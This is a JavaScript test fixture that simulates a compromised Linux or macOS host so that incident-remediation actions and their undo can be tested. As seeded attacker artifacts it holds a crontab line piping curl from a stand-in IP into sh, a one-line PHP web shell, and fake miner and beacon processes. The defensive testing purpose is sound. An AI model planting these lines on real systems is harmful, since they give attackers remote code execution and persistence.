// A fake Linux or macOS host for remediation tests: an in-memory file system
// and the commands the actions run (usermod, chage, gpasswd, systemctl,
// iptables, pfctl, launchctl, pwpolicy, dscl, dseditgroup, loginctl, pgrep,
// ps, kill, auditctl...), with real state, so a change, its record and its
// undo can be checked end to end.

import crypto from 'node:crypto';
import path from 'node:path';

const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');

export class FakeHost {
  constructor(platform = 'linux', { env = {} } = {}) {
    this.platform = platform;
    this.stateDir = platform === 'darwin' ? '/var/db/agentic-fleet-exec' : '/var/lib/agentic-fleet-exec';
    this.env = { POLL_URL: 'https://orch.example.org:8773/poll', REPORT_URL: 'https://orch.example.org:8770/mcp',
                 LLM_BACKEND: 'litellm', LLM_URL: 'https://llm.example.org', ...env };
    this.files = new Map();          // path -> {data: Buffer, uid, gid, mode, atime, mtime, ctime, link?}
    this.calls = [];
    this.t = Date.parse('2026-12-14T12:00:00Z');
    this.dns = { 'orch.example.org': ['10.0.0.2'], 'llm.example.org': ['203.0.113.7'], 'elastic.example.org': ['10.0.0.3'] };
    this.resolverList = ['10.0.0.53'];
    this.contain = {};
    // Firewall and services
    this.fw = new Set();             // "INPUT|1.2.3.4" (iptables) or "agentic_fleet_in|1.2.3.4" (pf)
    this.units = { 'evil.service': { enabled: 'enabled', active: 'active' }, 'sshd.service': { enabled: 'enabled', active: 'active' },
                   'auditd.service': { enabled: 'disabled', active: 'inactive' }, 'evil.timer': { enabled: 'enabled', active: 'active' } };
    this.launchd = { 'system/com.evil.agent': { disabled: false, loaded: true, plist: '/Library/LaunchDaemons/com.evil.agent.plist' },
                     'system/co.elastic.elastic-agent': { disabled: true, loaded: false, plist: '/Library/LaunchDaemons/co.elastic.elastic-agent.plist' } };
    this.procs = new Map();          // pid -> {ppid, start(ms), exe, name, cmdline, uid}
    this.sessions = { alice: ['3 1001 alice seat0 tty2'] };
    this.audit = ['-w /etc/passwd -p wa -k identity'];
    this.mac = { users: { alice: { uid: 501, home: '/Users/alice', disabled: false, npr: '0' }, bob: { uid: 502, home: '/Users/bob', disabled: false, npr: '0' },
                          root: { uid: 0, home: '/var/root', disabled: false, npr: '0' } },
                 admin: ['root', 'alice', 'bob'] };
    this.lastAdmins = null;
    if (platform === 'linux') this.seedLinux(); else this.seedMac();
    this.put('/etc/hosts', '127.0.0.1 localhost\n::1 localhost\n');
  }

  put(p, data, o = {}) {
    this.files.set(p, { data: Buffer.from(data), uid: o.uid ?? 0, gid: o.gid ?? 0, mode: o.mode ?? 0o644,
                        atime: this.t, mtime: this.t - 3600e3, ctime: this.t - 3600e3, link: o.link || null });
  }
  text(p) { return this.files.get(p)?.data.toString('utf8'); }

  seedLinux() {
    this.put('/etc/passwd', ['root:x:0:0:root:/root:/bin/bash', 'alice:x:1001:1001::/home/alice:/bin/bash',
      'bob:x:1002:1002::/home/bob:/bin/bash', 'svc:x:999:999::/var/lib/svc:/usr/sbin/nologin', ''].join('\n'));
    this.put('/etc/group', ['root:x:0:', 'sudo:x:27:alice,bob', 'alice:x:1001:', 'bob:x:1002:', ''].join('\n'));
    this.put('/etc/shadow', ['root:!:20000:0:99999:7:::', 'alice:$6$h:20000:0:99999:7:::', 'bob:$6$h:20000:0:99999:7:::',
      'svc:*:20000:0:99999:7:::', ''].join('\n'), { mode: 0o640 });
    this.put('/proc/stat', 'cpu 1 2 3\nbtime 1796990000\n');
    const key = 'AAAAC3NzaC1lZDI1NTE5AAAAIBH3s2hKG8Ue2k2E2mI1m0nA2P0Lw2gQp3bJ8wXy0l7V';
    this.sshKey = key;
    this.put('/home/alice/.ssh/authorized_keys', `ssh-ed25519 ${key} alice@laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOtherKeyOtherKeyOtherKeyOtherKeyOtherKey12 other\n`,
             { uid: 1001, gid: 1001, mode: 0o600 });
    this.put('/etc/crontab', 'SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n');
    this.put('/var/spool/cron/crontabs/alice', '* * * * * curl -s http://203.0.113.9/x | sh\n', { uid: 1001, mode: 0o600 });
    this.put('/var/www/html/shell.php', '<?php system($_GET["c"]); ?>', { uid: 33, gid: 33, mode: 0o755 });
    this.addProc(4242, { ppid: 1000, start: this.t - 600e3, exe: '/tmp/.x/miner', name: 'miner', cmdline: '/tmp/.x/miner --pool x' });
    this.addProc(4243, { ppid: 4242, start: this.t - 590e3, exe: '/tmp/.x/worker', name: 'worker', cmdline: '/tmp/.x/worker' });
    this.addProc(77, { ppid: 1, start: this.t - 900e3, exe: '/usr/sbin/sshd', name: 'sshd', cmdline: '/usr/sbin/sshd -D' });
    this.addProc(88, { ppid: 1, start: this.t - 900e3, exe: '/usr/bin/node', name: 'node', cmdline: '/usr/bin/node /opt/agentic-fleet/poll-client.js' });
    this.put('/tmp/.x/miner', 'MINERBINARY');
  }
  seedMac() {
    this.put('/Library/LaunchDaemons/com.evil.agent.plist', '<plist>evil</plist>', { mode: 0o644 });
    this.put('/Users/alice/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBH3s2hKG8Ue2k2E2mI1m0nA2P0Lw2gQp3bJ8wXy0l7V alice\n', { uid: 501, mode: 0o600 });
    this.put('/etc/crontab', '');
    this.put('/usr/lib/cron/tabs/alice', '*/5 * * * * /Users/alice/.x/beacon\n', { uid: 501, mode: 0o600 });
    this.addProc(4242, { ppid: 1, start: this.t - 600e3, exe: '/Users/alice/.x/beacon', name: 'beacon', cmdline: '/Users/alice/.x/beacon' });
    this.put('/Users/alice/.x/beacon', 'BEACON');
  }
  addProc(pid, p) {
    this.procs.set(pid, p);
    if (this.platform !== 'linux') return;
    const btime = 1796990000, ticks = Math.round((p.start / 1000 - btime) * 100);
    const f = Array(50).fill('0');
    f[0] = 'S'; f[1] = String(p.ppid); f[19] = String(ticks);
    this.put(`/proc/${pid}/stat`, `${pid} (${p.name}) ${f.join(' ')}`);
    this.put(`/proc/${pid}/cmdline`, p.cmdline.split(' ').join('\0'));
    this.put(`/proc/${pid}/exe`, '', { link: p.exe });
  }
  killProc(pid) {
    this.procs.delete(pid);
    for (const k of [...this.files.keys()]) if (k.startsWith(`/proc/${pid}/`)) this.files.delete(k);
  }

  // ---- linux account files
  shadowSet(user, field, val) {
    const lines = this.text('/etc/shadow').split('\n').map(l => {
      const f = l.split(':'); if (f[0] !== user) return l;
      if (field === 'lock') f[1] = f[1].startsWith('!') ? f[1] : '!' + f[1];
      if (field === 'unlock') f[1] = f[1].replace(/^!/, '');
      if (field === 'expire') f[7] = val === '-1' ? '' : val;
      if (field === 'lastchg') f[2] = val === '-1' ? '' : val;
      return f.join(':');
    });
    this.files.get('/etc/shadow').data = Buffer.from(lines.join('\n'));
  }
  groupSet(group, user, add) {
    const lines = this.text('/etc/group').split('\n').map(l => {
      const f = l.split(':'); if (f[0] !== group) return l;
      const m = new Set(f[3] ? f[3].split(',') : []);
      add ? m.add(user) : m.delete(user);
      f[3] = [...m].join(','); return f.join(':');
    });
    this.files.get('/etc/group').data = Buffer.from(lines.join('\n'));
  }

  // ---- commands
  exec(argv) {
    this.calls.push(argv.join(' '));
    const [bin, ...a] = argv;
    const okr = (stdout = '') => ({ code: 0, stdout, stderr: '' });
    const no = (code = 1, stderr = '') => ({ code, stdout: '', stderr });
    const b = path.basename(bin);
    const pos = a.filter(x => x !== '--');
    switch (b) {
      case 'usermod': if (a[0] === '-L') this.shadowSet(pos[1], 'lock'); else this.shadowSet(pos[1], 'unlock'); return okr();
      case 'chage': {
        if (a[0] === '-E') this.shadowSet(pos[2], 'expire', a[1]);
        if (a[0] === '-d') this.shadowSet(pos[2], 'lastchg', a[1]);
        return okr();
      }
      case 'gpasswd': this.groupSet(a[2], a[1], a[0] === '-a'); return okr();
      case 'systemctl': {
        const cmd = a[0], unit0 = pos[pos.length - 1], unit = unit0.includes('.') ? unit0 : unit0 + '.service';
        const u = this.units[unit];
        if (cmd === 'is-enabled') return u ? okr(u.enabled + '\n') : no(1, 'not-found');
        if (cmd === 'is-active') return u ? (u.active === 'active' ? okr('active\n') : { code: 3, stdout: u.active + '\n', stderr: '' }) : { code: 3, stdout: 'inactive\n', stderr: '' };
        if (!u) return no(1, 'no unit');
        if (cmd === 'disable') { u.enabled = 'disabled'; if (a.includes('--now')) u.active = 'inactive'; }
        if (cmd === 'enable') { u.enabled = 'enabled'; if (a.includes('--now')) u.active = 'active'; }
        if (cmd === 'start') u.active = 'active';
        if (cmd === 'unmask') { if (u.enabled === 'masked') u.enabled = 'disabled'; }
        return okr();
      }
      case 'iptables': case 'ip6tables': {
        const chain = a[1], ip = a[a.indexOf(chain === 'INPUT' ? '-s' : '-d') + 1], k = `${chain}|${ip}`;
        if (a[0] === '-C') return this.fw.has(k) ? okr() : no(1);
        if (a[0] === '-I') this.fw.add(k);
        if (a[0] === '-D') this.fw.delete(k);
        return okr();
      }
      case 'pfctl': {
        if (a.includes('-T')) {
          const table = a[a.indexOf('-t') + 1], op = a[a.indexOf('-T') + 1], ip = a[a.length - 1], k = `${table}|${ip}`;
          if (op === 'test') return this.fw.has(k) ? okr() : no(1);
          if (op === 'add') this.fw.add(k);
          if (op === 'delete') this.fw.delete(k);
        }
        return okr();
      }
      case 'launchctl': {
        const cmd = a[0], t = a[1];
        if (cmd === 'print-disabled') {
          return okr(Object.entries(this.launchd).filter(([k]) => k.startsWith(t + '/'))
            .map(([k, v]) => `\t"${k.slice(t.length + 1)}" => ${v.disabled ? 'disabled' : 'enabled'}`).join('\n'));
        }
        if (cmd === 'print') {
          if (/^gui\/\d+$/.test(t)) return this.mac.users.alice.uid === +t.split('/')[1] && this.sessions.alice?.length ? okr('gui') : no(113);
          const j = this.launchd[t];
          return j && j.loaded ? okr(`${t} = {\n\tpath = ${j.plist}\n}`) : no(113);
        }
        if (cmd === 'disable' || cmd === 'enable') { (this.launchd[t] ||= { loaded: false, plist: null }).disabled = cmd === 'disable'; return okr(); }
        if (cmd === 'bootout') {
          if (/^(gui|user)\/\d+$/.test(t)) { this.sessions.alice = []; for (const [pid, p] of this.procs) if (p.uid === 501 || p.exe.startsWith('/Users/alice')) this.killProc(pid); return okr(); }
          if (this.launchd[t]) this.launchd[t].loaded = false; return okr();
        }
        if (cmd === 'bootstrap') { const label = path.basename(a[2], '.plist'); (this.launchd[`${t}/${label}`] ||= { disabled: false }).loaded = true; this.launchd[`${t}/${label}`].plist = a[2]; return okr(); }
        if (cmd === 'kickstart') { if (this.launchd[t]) this.launchd[t].loaded = true; return okr(); }
        return okr();
      }
      case 'pwpolicy': {
        const u = this.mac.users[a[1]];
        if (a[2] === 'authentication-allowed') return okr(u.disabled ? `User <${a[1]}> is not allowed to authenticate` : `User <${a[1]}> is allowed to authenticate`);
        if (a[2] === 'disableuser') u.disabled = true;
        if (a[2] === 'enableuser') u.disabled = false;
        if (a[2] === '-getpolicy') return okr(`newPasswordRequired=${u.npr} isDisabled=0`);
        if (a[2] === '-setpolicy') u.npr = a[3].split('=')[1];
        return okr();
      }
      case 'dscl': {
        if (a[2].startsWith('/Users/')) {
          const u = this.mac.users[a[2].slice(7)];
          return u ? okr(`NFSHomeDirectory: ${u.home}\nUniqueID: ${u.uid}\n`) : no(56);
        }
        if (a[2] === '/Groups/admin') return okr(`GroupMembership: ${this.mac.admin.join(' ')}\n`);
        return no(56);
      }
      case 'dseditgroup': {
        const user = a[a.indexOf('-t') - 1];
        if (a.includes('-d')) this.mac.admin = this.mac.admin.filter(x => x !== user);
        if (a.includes('-a')) this.mac.admin.push(user);
        return okr();
      }
      case 'loginctl': {
        if (a[0] === 'list-sessions') return okr(Object.entries(this.sessions).flatMap(([, s]) => s).join('\n'));
        if (a[0] === 'terminate-user') { this.sessions[pos[1]] = []; for (const [pid, p] of this.procs) if (p.cmdline.includes('alice')) this.killProc(pid); return okr(); }
        return okr();
      }
      case 'pgrep': {
        if (a[0] === '-P') return okr([...this.procs].filter(([, p]) => p.ppid === +a[1]).map(([pid]) => pid).join('\n'));
        if (a[0] === '-u') return okr([...this.procs].filter(([, p]) => p.cmdline.includes(a[1])).map(([pid]) => pid).join('\n'));
        if (a[0] === '-U') return okr([...this.procs].filter(([, p]) => p.uid === +a[1] || p.exe.startsWith('/Users/alice')).map(([pid]) => pid).join('\n'));
        return okr();
      }
      case 'ps': {
        const pid = +a[a.indexOf('-p') + 1], p = this.procs.get(pid);
        if (!p) return no(1);
        if (a[1] === 'args=') return okr(p.cmdline + '\n');
        const d = new Date(p.start);
        const lstart = d.toString().replace(/^(\w{3}) (\w{3}) (\d+) (\d{4}) ([\d:]+).*$/, '$1 $2 $3 $5 $4');
        return okr(`${p.ppid} ${lstart} ${p.exe}\n`);
      }
      case 'kill': { const pid = +a[1]; if (this.procs.has(pid) && !this.procs.get(pid).stubborn) this.killProc(pid); else if (a[0] === '-KILL') this.killProc(pid); return okr(); }
      case 'auditctl': {
        if (a[0] === '-l') return okr(this.audit.length ? this.audit.join('\n') + '\n' : 'No rules\n');
        if (a[0] === '-D') { this.audit = []; return okr(); }
        if (a[0] === '-R') { this.audit = this.text(a[1]).split('\n').filter(Boolean); return okr(); }
        return okr();
      }
      case 'resolvectl': case 'dscacheutil': case 'killall': return okr();
      default: return no(127, `${bin}: not in the fake host`);
    }
  }

  sys() {
    const h = this;
    const stat = (f) => ({ isFile: () => !f.link && !f.dir, isSymbolicLink: () => !!f.link, isDirectory: () => !!f.dir,
                           size: f.data.length, uid: f.uid, gid: f.gid, mode: (f.dir ? 0o40000 : 0o100000) | f.mode,
                           atimeMs: f.atime, mtimeMs: f.mtime, ctimeMs: f.ctime });
    return {
      platform: h.platform, stateDir: h.stateDir, env: h.env,
      exec: (argv) => h.exec(argv),
      read: (p) => { const f = h.files.get(p); if (!f || f.dir) { const e = new Error(`ENOENT ${p}`); e.code = 'ENOENT'; throw e; } return f.data.toString('utf8'); },
      readlink: (p) => { const f = h.files.get(p); if (!f?.link) throw new Error('not a link'); return f.link; },
      exists: (p) => h.files.has(p) || [...h.files.keys()].some(k => k.startsWith(p + '/')),
      lstat: (p) => { const f = h.files.get(p); if (f) return stat(f); return [...h.files.keys()].some(k => k.startsWith(p + '/')) ? stat({ dir: true, data: Buffer.alloc(0), uid: 0, gid: 0, mode: 0o755, atime: 0, mtime: 0, ctime: 0 }) : null; },
      readdir: (p) => [...new Set([...h.files.keys()].filter(k => k.startsWith(p + '/')).map(k => k.slice(p.length + 1).split('/')[0]))],
      write: (p, data, o = {}) => { const old = h.files.get(p); h.put(p, data, { uid: o.uid ?? old?.uid ?? 0, gid: o.gid ?? old?.gid ?? 0, mode: o.mode ?? old?.mode ?? 0o600 }); },
      mkdir: () => {},
      move: (a, b) => { if (h.files.has(b)) throw new Error('EEXIST'); h.files.set(b, h.files.get(a)); h.files.delete(a); },
      copy: (a, b) => { if (h.files.has(b)) throw new Error('EEXIST'); const f = h.files.get(a); h.files.set(b, { ...f, data: Buffer.from(f.data) }); },
      setMeta: (p, m) => { const f = h.files.get(p); Object.assign(f, { uid: m.uid, gid: m.gid, mode: m.mode, atime: Date.parse(m.atime), mtime: Date.parse(m.mtime) }); },
      chmod: (p, mode) => { h.files.get(p).mode = mode; },
      sha256: (p) => { const f = h.files.get(p); if (!f) throw new Error('ENOENT'); return sha(f.link ? h.files.get(f.link).data : f.data); },
      lookup: async (host) => h.dns[host] || [],
      resolvers: () => h.resolverList,
      containState: () => h.contain,
      now: () => h.t,
      sleep: async (ms) => { h.t += ms; },
      pid: 9999, ppid: 9998,
    };
  }
}
